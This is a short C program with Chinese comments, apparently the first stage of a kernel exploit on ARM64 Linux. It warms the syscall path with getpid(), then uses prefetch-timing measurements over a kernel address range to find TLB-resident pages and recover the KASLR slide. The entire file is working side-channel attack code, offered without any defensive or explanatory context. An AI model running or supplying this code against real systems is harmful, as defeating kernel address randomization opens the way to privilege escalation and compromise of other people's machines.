// stage1_hot.c — 单线程钉核：每测一页前先调一次 getpid()，把 syscall 路径的代码页“烤热”到 TLB，
// 然后 4KB 粒度扫窗口，找 TLB 命中页 -> 直接得 slide。
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
#include <sys/syscall.h>

static inline uint64_t ctr(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static int REPS=256;
static int batch(uint64_t a){ uint64_t t0=ctr(); for(int i=0;i<REPS;i++) prfm(a); return (int)(ctr()-t0); }

int main(int argc,char**argv){
    uint64_t lo=0xffffff8008000000ULL, hi=0xffffff805b300000ULL, step=0x1000;
    int thr = 4;
    if(argc>2){ lo=strtoull(argv[1],0,0); hi=strtoull(argv[2],0,0);}
    if(argc>3) thr=atoi(argv[3]);
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(0,&set); sched_setaffinity(0,sizeof(set),&set);

    size_t n=(hi-lo)/step;
    for(size_t i=0;i<n;i++){
        uint64_t a = lo + i*step;
        syscall(SYS_getpid);                  /* 烤热 syscall 路径 */
        int t1 = batch(a);
        syscall(SYS_getpid);
        int t2 = batch(a);
        int t = t1<t2?t1:t2;
        if(t<=thr) printf("%016llx %d\n", (unsigned long long)a, t);
    }
    printf("# done %zu pages\n", n);
    return 0;
}
